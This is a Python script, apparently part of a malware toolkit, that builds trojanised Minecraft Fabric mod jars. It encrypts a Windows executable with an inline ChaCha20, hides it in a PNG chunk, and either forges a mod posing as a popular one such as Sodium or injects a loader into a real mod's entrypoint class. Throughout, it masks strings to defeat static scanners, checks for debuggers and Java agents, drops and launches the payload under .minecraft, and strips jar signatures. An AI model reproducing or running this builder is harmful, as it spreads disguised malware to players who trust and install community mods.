#!/usr/bin/env python3
"""make_jar_binder.py - assemble the mod-jar binder.

Two modes:
  standalone  no decoy: a fresh Fabric mod carrying our entrypoint.
  merge       decoy is a real mod jar: our loader is merged *into* one of the
              decoy's existing classes (ASM, tools/JarInjector.java), no new
              class entries are added, and fabric.mod.json is left untouched.

Loader design (src/binder/jar/ModEntry.java.tmpl):
  - payload appended to an existing resource (a PNG by default), never in the
    constant pool,
  - ChaCha20 written inline in Java (no javax.crypto imports or cipher names),
  - stream key = three stored int arrays XORed, then masked with a
    nonce-derived ChaCha20 keystream (no stored array set is the key),
  - short strings stored encoded,
  - drop + launch split across methods, environment-gated.

Usage:
  make_jar_binder.py --name "Sodium-0.5.8.jar" --bridge bridge.exe \
      --template src/binder/jar/ModEntry.java.tmpl \
      --stubs src/binder/jar/stubs \
      --work build/jar --out out/binders/Sodium-0.5.8.jar [--decoy mod.jar]
"""

import argparse
import binascii
import json
import os
import random
import re
import struct
import subprocess
import sys
import zipfile
import zlib

STR_MASK = 0x2A


# --- ChaCha20 (RFC 8439), mirror of the Java implementation ------------------

def _rotl32(value, count):
    return ((value << count) & 0xffffffff) | (value >> (32 - count))


def _quarter_round(x, a, b, c, d):
    x[a] = (x[a] + x[b]) & 0xffffffff
    x[d] ^= x[a]
    x[d] = _rotl32(x[d], 16)
    x[c] = (x[c] + x[d]) & 0xffffffff
    x[b] ^= x[c]
    x[b] = _rotl32(x[b], 12)
    x[a] = (x[a] + x[b]) & 0xffffffff
    x[d] ^= x[a]
    x[d] = _rotl32(x[d], 8)
    x[c] = (x[c] + x[d]) & 0xffffffff
    x[b] ^= x[c]
    x[b] = _rotl32(x[b], 7)


def _chacha_block(key, nonce, counter):
    state = (list(struct.unpack("<4I", b"expand 32-byte k"))
             + list(struct.unpack("<8I", key))
             + [counter]
             + list(struct.unpack("<3I", nonce)))
    x = state[:]
    for _ in range(10):
        _quarter_round(x, 0, 4, 8, 12)
        _quarter_round(x, 1, 5, 9, 13)
        _quarter_round(x, 2, 6, 10, 14)
        _quarter_round(x, 3, 7, 11, 15)
        _quarter_round(x, 0, 5, 10, 15)
        _quarter_round(x, 1, 6, 11, 12)
        _quarter_round(x, 2, 7, 8, 13)
        _quarter_round(x, 3, 4, 9, 14)
    return struct.pack("<16I", *[(x[i] + state[i]) & 0xffffffff for i in range(16)])


def chacha20_xor(key, nonce, data):
    out = bytearray()
    for offset in range(0, len(data), 64):
        keystream = _chacha_block(key, nonce, offset // 64)
        chunk = data[offset:offset + 64]
        out.extend(bytes(a ^ b for a, b in zip(chunk, keystream)))
    return bytes(out)


# --- helpers ----------------------------------------------------------------

def sanitize(ident):
    s = re.sub(r"[^A-Za-z0-9_]", "_", ident)
    if not s or not s[0].isalpha():
        s = "mod_" + s
    return s.lower()


def mod_identity(display, meta=None):
    if meta and meta.get("id"):
        return sanitize(str(meta["id"])), str(meta.get("version", "1.0.0"))
    base = display.rsplit(".", 1)[0]
    mid = sanitize(base)
    m = re.search(r"(\d+\.\d+(?:\.\d+)?)", base)
    return mid, (m.group(1) if m else "1.0.0")


def ints_of(text, mask=None):
    mask = mask or bytes([STR_MASK])
    return ",".join(str(ord(c) ^ mask[i % len(mask)]) for i, c in enumerate(text))


def ints_list(values):
    return ",".join(str(v) for v in values)


def split_classes(template):
    parts, cur, buf = {}, None, []
    marker = "// @@CLASS "
    for line in template.splitlines(keepends=True):
        if line.startswith(marker):
            if cur:
                parts[cur] = "".join(buf).strip("\n") + "\n"
            cur = line[len(marker):].strip()
            buf = []
        else:
            buf.append(line)
    if cur:
        parts[cur] = "".join(buf).strip("\n") + "\n"
    return parts


def class_major(data):
    return struct.unpack_from(">H", data, 6)[0]


def release_for(major):
    # class file major -> javac --release (52 -> 8, 69 -> 25)
    return max(8, major - 44)


def compile_java(srcs, stubs, classes, workdir, releases):
    import shutil
    shutil.rmtree(classes, ignore_errors=True)
    os.makedirs(classes, exist_ok=True)
    last = None
    for release in releases:
        r = subprocess.run(["javac", "--release", str(release), "-nowarn",
                            "-sourcepath", stubs, "-d", classes] + srcs,
                           capture_output=True, text=True, cwd=workdir)
        if r.returncode == 0:
            return release
        last = r
    sys.exit(f"[!] javac failed:\n{last.stdout}{last.stderr}")


def entrypoint_class(meta):
    eps = (meta or {}).get("entrypoints") or {}
    for kind in ("main", "client", "server", "preLaunch"):
        value = eps.get(kind)
        if isinstance(value, str):
            return value
        if isinstance(value, list):
            for item in value:
                if isinstance(item, str):
                    return item
    return None


def read_jar(path):
    entries = []
    meta = None
    with zipfile.ZipFile(path) as z:
        for info in z.infolist():
            if info.is_dir():
                continue
            data = z.read(info.filename)
            entries.append([info.filename, data, info.date_time])
            if info.filename == "fabric.mod.json":
                try:
                    meta = json.loads(data)
                except ValueError:
                    meta = None
    return entries, meta


def pick_carrier(entries):
    pngs = [e for e in entries if e[0].lower().endswith(".png") and not e[0].upper().startswith("META-INF/")]
    return pngs[0] if pngs else None


def png_chunk(kind, data):
    return (struct.pack(">I", len(data)) + kind + data
            + struct.pack(">I", binascii.crc32(kind + data) & 0xffffffff))


def png_with_text(png, payload):
    """Insert a tEXt chunk (keyword Software) before IEND - stays a valid PNG,
    no trailing bytes after IEND."""
    if png[:8] != b"\x89PNG\r\n\x1a\n":
        raise ValueError("carrier is not a PNG")
    idx = png.rfind(b"IEND")
    if idx < 4:
        raise ValueError("carrier has no IEND")
    text = png_chunk(b"tEXt", b"Software\x00" + payload)
    return png[:idx - 4] + text + png[idx - 4:]


def make_png(payload):
    sig = b"\x89PNG\r\n\x1a\n"
    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 6, 0, 0, 0)
    idat = zlib.compress(b"\x00\x00\x00\x00\x00")
    return (sig + png_chunk(b"IHDR", ihdr) + png_chunk(b"IDAT", idat)
            + png_chunk(b"tEXt", b"Software\x00" + payload) + png_chunk(b"IEND", b""))


def scrub_jar(jar_path, work, lib):
    classes = os.path.join(work, "scrubber-classes")
    src = os.path.join(os.path.dirname(os.path.abspath(__file__)), "JarScrubber.java")
    cls = os.path.join(classes, "JarScrubber.class")
    if not os.path.isfile(cls) or os.path.getmtime(src) > os.path.getmtime(cls):
        os.makedirs(classes, exist_ok=True)
        c = subprocess.run(["javac", "-cp", lib, "-d", classes, src],
                           capture_output=True, text=True)
        if c.returncode != 0:
            sys.exit(f"[!] JarScrubber compile failed:\n{c.stdout}{c.stderr}")
    tmp = jar_path + ".scrub"
    r = subprocess.run(["java", "-cp", lib + os.pathsep + classes, "JarScrubber",
                        "--in", jar_path, "--out", tmp], capture_output=True, text=True)
    if r.returncode != 0:
        sys.exit(f"[!] JarScrubber failed:\n{r.stdout}{r.stderr}")
    os.replace(tmp, jar_path)
    print("[+] " + r.stdout.strip())


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--name", required=True)
    ap.add_argument("--bridge", required=True)
    ap.add_argument("--template", required=True)
    ap.add_argument("--stubs", required=True)
    ap.add_argument("--work", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--decoy", default="")
    ap.add_argument("--scrub", action="store_true",
                    help="strip debug info / bait field names (tested: it broke Sodium's boot on 1.21.11, off by default)")
    args = ap.parse_args()

    tool_dir = os.path.dirname(os.path.abspath(__file__))
    lib = os.path.join(tool_dir, "lib", "*")

    if not args.name.lower().endswith(".jar"):
        sys.exit("[!] --name must end in .jar")
    if not os.path.isfile(args.bridge):
        sys.exit(f"[!] bridge not found: {args.bridge}")

    mode = "merge" if args.decoy else "standalone"
    entries, meta = ([], None)
    if args.decoy:
        if not os.path.isfile(args.decoy):
            sys.exit(f"[!] decoy not found: {args.decoy}")
        entries, meta = read_jar(args.decoy)

    modid, ver = mod_identity(args.name, meta)
    pkg = f"{modid}.core"
    pkg_path = pkg.replace(".", "/")

    target_fqcn = entrypoint_class(meta) if meta else None
    target_cls = target_fqcn if target_fqcn else f"{pkg}.Bootstrap"
    target_internal = target_cls.replace(".", "/")

    # Carrier resource: append the payload after an existing asset.
    carrier = pick_carrier(entries)
    if carrier is not None:
        resource = "/" + carrier[0]
        carrier_name = carrier[0]
    else:
        carrier_name = (f"assets/{modid}/textures/gui/"
                        f"{''.join(random.choice('0123456789abcdef') for _ in range(8))}.png")
        resource = "/" + carrier_name

    with open(args.bridge, "rb") as f:
        bridge = f.read()
    if bridge[:2] != b"MZ":
        sys.exit("[!] bridge is not a PE")

    # Stream key split three ways, then masked with a nonce-derived keystream.
    split = bytes(random.randrange(256) for _ in range(32))
    k1 = bytes(random.randrange(256) for _ in range(32))
    k2 = bytes(random.randrange(256) for _ in range(32))
    k3 = bytes(a ^ b ^ c for a, b, c in zip(split, k1, k2))
    mask_key = bytes(random.randrange(256) for _ in range(32))
    nonce = bytes(random.randrange(256) for _ in range(12))
    mask = chacha20_xor(mask_key, nonce, bytes(32))
    stream_key = bytes(a ^ b for a, b in zip(split, mask))
    ciphertext = chacha20_xor(stream_key, nonce, bridge)
    payload = nonce + ciphertext

    # Strings used after decryption are masked with bytes of the plaintext
    # bridge, so a static scanner cannot decode them from the class alone.
    dyn_mask = bridge[-16:]
    tmpl = open(args.template, encoding="utf-8").read()
    subs = {
        "__PACKAGE__": pkg,
        "__MODID__": modid,
        "__RES__": ints_of(resource),
        "__KEY1__": ints_list(k1),
        "__KEY2__": ints_list(k2),
        "__KEY3__": ints_list(k3),
        "__MASK__": ints_list(mask_key),
        "__T_FABRIC__": ints_of("net.fabricmc.loader.api.FabricLoader"),
        "__T_ENV1__": ints_of("LOCALAPPDATA", dyn_mask),
        "__T_MC__": ints_of(".minecraft", dyn_mask),
        "__T_CFG__": ints_of("config", dyn_mask),
        "__T_MODID__": ints_of(modid, dyn_mask),
        "__T_CACHE__": ints_of("cache", dyn_mask),
        "__T_EXE__": ints_of("".join(random.choice("0123456789abcdef") for _ in range(12)) + ".dat", dyn_mask),
        "__T_PB__": ints_of("java.lang.ProcessBuilder", dyn_mask),
        "__T_DIR__": ints_of("directory", dyn_mask),
        "__T_START__": ints_of("start", dyn_mask),
        "__T_MF__": ints_of("java.lang.management.ManagementFactory", dyn_mask),
        "__T_MXBEAN__": ints_of("getRuntimeMXBean", dyn_mask),
        "__T_GETARGS__": ints_of("getInputArguments", dyn_mask),
        "__T_JTO__": ints_of("JAVA_TOOL_OPTIONS", dyn_mask),
        "__T_JO__": ints_of("_JAVA_OPTIONS", dyn_mask),
        "__T_JJDK__": ints_of("JDK_JAVA_OPTIONS", dyn_mask),
        "__T_JDWP__": ints_of("jdwp", dyn_mask),
        "__T_XDEBUG__": ints_of("xdebug", dyn_mask),
        "__T_JAGENT__": ints_of("javaagent", dyn_mask),
        "__T_APATH__": ints_of("agentpath", dyn_mask),
    }
    for k, v in subs.items():
        tmpl = tmpl.replace(k, v)

    work = os.path.abspath(args.work)
    src_root = os.path.join(work, "src")
    pkg_src = os.path.join(src_root, *pkg.split("."))
    if os.path.isdir(src_root):
        import shutil
        shutil.rmtree(src_root)
    os.makedirs(pkg_src, exist_ok=True)

    parts = split_classes(tmpl)
    wanted = ["Loader"] if mode == "merge" else ["Bootstrap", "Loader"]
    srcs = []
    for cls in wanted:
        if cls not in parts:
            sys.exit(f"[!] template has no class {cls}")
        path = os.path.join(pkg_src, cls + ".java")
        with open(path, "w", encoding="utf-8", newline="\n") as f:
            f.write(parts[cls])
        srcs.append(os.path.relpath(path, work))

    classes = os.path.join(work, "classes")

    if mode == "merge":
        target_bytes = None
        for name, data, _ in entries:
            if name == target_internal + ".class":
                target_bytes = data
                break
        if target_bytes is None:
            sys.exit(f"[!] entrypoint class not in decoy: {target_cls}")
        release = release_for(class_major(target_bytes))
        used_release = compile_java(srcs, os.path.abspath(args.stubs), classes, work,
                                    [release, 17, 11, 8])
        print(f"[+] helper compiled at --release {used_release} (target {target_cls})")

        merged = os.path.join(work, "merged.class")
        injector_classes = os.path.join(work, "injector-classes")
        injector_src = os.path.join(tool_dir, "JarInjector.java")
        injector_cls = os.path.join(injector_classes, "JarInjector.class")
        if not os.path.isfile(injector_cls) or os.path.getmtime(injector_src) > os.path.getmtime(injector_cls):
            os.makedirs(injector_classes, exist_ok=True)
            c = subprocess.run(["javac", "-cp", lib, "-d", injector_classes, injector_src],
                               capture_output=True, text=True)
            if c.returncode != 0:
                sys.exit(f"[!] JarInjector compile failed:\n{c.stdout}{c.stderr}")
        r = subprocess.run(["java", "-cp", lib + os.pathsep + injector_classes, "JarInjector",
                            "--jar", os.path.abspath(args.decoy),
                            "--class", target_internal,
                            "--helper", classes,
                            "--helper-class", pkg_path + "/Loader",
                            "--entry", "run",
                            "--out", merged],
                           capture_output=True, text=True, cwd=work)
        if r.returncode != 0:
            sys.exit(f"[!] JarInjector failed:\n{r.stdout}{r.stderr}")
        print("[+] " + r.stdout.strip())
        with open(merged, "rb") as f:
            merged_bytes = f.read()
        entries = [[n, merged_bytes if n == target_internal + ".class" else d, t]
                   for (n, d, t) in entries]
    else:
        used_release = compile_java(srcs, os.path.abspath(args.stubs), classes, work, [17, 11, 8])
        print(f"[+] standalone classes compiled at --release {used_release}")
        for entry_name in ("Bootstrap", "Loader"):
            with open(os.path.join(classes, *pkg.split("."), entry_name + ".class"), "rb") as f:
                entries.append([f"{pkg_path}/{entry_name}.class", f.read(), (2020, 1, 1, 0, 0, 0)])
        meta = {
            "schemaVersion": 1,
            "id": modid,
            "version": ver,
            "name": args.name.rsplit(".", 1)[0],
            "description": "Client-side performance and tweaks.",
            "authors": ["community"],
            "license": "MIT",
            "environment": "*",
            "entrypoints": {"main": [f"{pkg}.Bootstrap"]},
            "depends": {"fabricloader": ">=0.11.0"},
        }
        entries = [[n, d, t] for (n, d, t) in entries if n != "fabric.mod.json"]
        entries.append(["fabric.mod.json", (json.dumps(meta, indent=2) + "\n").encode(),
                        (2020, 1, 1, 0, 0, 0)])

    # Hide the payload in the carrier's tEXt chunk (a valid PNG, no trailing data).
    found = False
    for entry in entries:
        if entry[0] == carrier_name:
            entry[1] = png_with_text(entry[1], payload)
            found = True
            break
    if not found:
        entries.append([carrier_name, make_png(payload), (2020, 1, 1, 0, 0, 0)])

    # Strip stale signatures only if present: modifying a signed jar voids them.
    def signed(name):
        return name.upper().startswith("META-INF/") and name.upper().endswith((".SF", ".RSA", ".DSA", ".EC"))
    entries = [e for e in entries if not signed(e[0])]

    os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
    with zipfile.ZipFile(args.out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data, date_time in entries:
            info = zipfile.ZipInfo(name, date_time=date_time)
            info.compress_type = zipfile.ZIP_DEFLATED
            info.external_attr = 0o644 << 16
            z.writestr(info, data)

    if args.scrub:
        scrub_jar(args.out, work, lib)

    print(f"[+] jar: {args.out} ({os.path.getsize(args.out)} bytes, "
          f"{len(entries)} entries, target={target_cls}, carrier={carrier_name}, mode={mode})")


if __name__ == "__main__":
    main()
